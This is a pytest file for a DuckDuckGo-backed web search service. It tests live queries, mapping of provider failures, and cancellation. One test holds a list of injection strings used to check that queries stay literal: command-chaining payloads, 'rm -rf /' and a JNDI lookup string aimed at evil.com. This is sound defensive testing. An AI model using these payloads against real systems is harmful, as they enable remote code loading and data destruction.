"""Real live Web Search tests and failure-injection testing against DuckDuckGo (Phase 2.15)."""

import asyncio

import pytest

from mj.tools.web.search.errors import (
    WebSearchAuthError,
    WebSearchCancelledError,
    WebSearchInvalidQueryError,
    WebSearchProviderUnavailableError,
    WebSearchTimeoutError,
)
from mj.tools.web.search.models import SafeSearchLevel
from mj.tools.web.search.provider import DuckDuckGoSearchProvider
from mj.tools.web.search.security import is_safe_url
from mj.tools.web.search.service import WebSearchService


@pytest.mark.asyncio
async def test_real_live_web_search_duckduckgo():
    """Test 1: Real live DuckDuckGo web search query."""
    provider = DuckDuckGoSearchProvider()
    service = WebSearchService(provider=provider)

    try:
        data = await service.search(
            query="Python official documentation",
            max_results=3,
            safe_search=SafeSearchLevel.MODERATE,
            timeout_seconds=15.0,
        )

        assert data.status in {"COMPLETED", "EMPTY"}
        assert data.provider == "duckduckgo"
        assert data.verified is True
        assert data.execution_time_ms >= 0.0

        if data.results:
            assert len(data.results) <= 3
            top = data.results[0]
            assert top.title
            assert top.url.startswith("http://") or top.url.startswith("https://")
            assert is_safe_url(top.url)[0] is True
    except (WebSearchTimeoutError, WebSearchProviderUnavailableError):
        # Gracefully handle live network availability in offline environments
        pytest.skip("Live external internet search endpoint unavailable.")


@pytest.mark.asyncio
async def test_real_current_query_search():
    """Test 2: Obviously current query ("latest technology news")."""
    provider = DuckDuckGoSearchProvider()
    service = WebSearchService(provider=provider)

    try:
        data = await service.search(
            query="latest technology news",
            max_results=3,
            timeout_seconds=15.0,
        )
        assert data.query == "latest technology news"
        assert data.verified is True
        if data.results:
            assert data.results[0].retrieved_at is not None
    except (WebSearchTimeoutError, WebSearchProviderUnavailableError):
        pytest.skip("Live external internet search endpoint unavailable.")


@pytest.mark.asyncio
async def test_real_no_results_search():
    """Test 3: Search an intentionally unique query that returns empty results safely."""
    provider = DuckDuckGoSearchProvider()
    service = WebSearchService(provider=provider)

    try:
        unique_query = "zxyqwkjashdfkjahsdkfjhasdkjfh9876543210zyxwv"
        data = await service.search(query=unique_query, timeout_seconds=15.0)
        assert data.status in {"COMPLETED", "EMPTY"}
        assert data.verified is True
    except (WebSearchTimeoutError, WebSearchProviderUnavailableError):
        pytest.skip("Live external internet search endpoint unavailable.")


@pytest.mark.asyncio
async def test_real_provider_failure_injection():
    """Test 4: Failure injection verifying timeout, 503, auth, and rate limit mappings."""
    class FailingSearchProvider(DuckDuckGoSearchProvider):
        def __init__(self, failure_mode: str) -> None:
            super().__init__()
            self.failure_mode = failure_mode

        async def search(self, *args, **kwargs):
            if self.failure_mode == "timeout":
                raise WebSearchTimeoutError(1.0)
            if self.failure_mode == "503":
                raise WebSearchProviderUnavailableError(self.name, "503 Service Unavailable")
            if self.failure_mode == "auth":
                raise WebSearchAuthError(self.name, "401 Unauthorized")
            if self.failure_mode == "invalid_query":
                raise WebSearchInvalidQueryError("invalid", "Too long")
            raise RuntimeError("Unknown error")

    # 1. Timeout
    service_to = WebSearchService(provider=FailingSearchProvider("timeout"), max_retries=0)
    with pytest.raises(WebSearchTimeoutError):
        await service_to.search("query")

    # 2. 503 Service Unavailable
    service_503 = WebSearchService(provider=FailingSearchProvider("503"), max_retries=0)
    with pytest.raises(WebSearchProviderUnavailableError):
        await service_503.search("query")

    # 3. Auth Failure (No retries)
    service_auth = WebSearchService(provider=FailingSearchProvider("auth"), max_retries=2)
    with pytest.raises(WebSearchAuthError):
        await service_auth.search("query")

    # 4. Invalid Query (No retries)
    service_inv = WebSearchService(provider=FailingSearchProvider("invalid_query"), max_retries=2)
    with pytest.raises(WebSearchInvalidQueryError):
        await service_inv.search("query")


@pytest.mark.asyncio
async def test_real_security_injection_queries():
    """Test 5: Malicious query injection strings remain purely literal data."""
    malicious_inputs = [
        "foo && whoami",
        "foo; powershell -NoProfile -Command Get-Service",
        "foo | cmd /c echo pwned",
        "`rm -rf /`",
        "${jndi:ldap://evil.com/a}",
    ]
    provider = DuckDuckGoSearchProvider()
    service = WebSearchService(provider=provider, max_retries=0)

    for m in malicious_inputs:
        try:
            data = await service.search(m, timeout_seconds=5.0)
            assert data.query == m
            assert data.verified is True
        except (WebSearchTimeoutError, WebSearchProviderUnavailableError):
            continue


@pytest.mark.asyncio
async def test_real_search_cancellation():
    """Test 6: In-flight search cancellation."""
    cancel_evt = asyncio.Event()
    cancel_evt.set()

    service = WebSearchService(provider=DuckDuckGoSearchProvider())
    with pytest.raises(WebSearchCancelledError):
        await service.search("cancellation test", cancellation_event=cancel_evt)
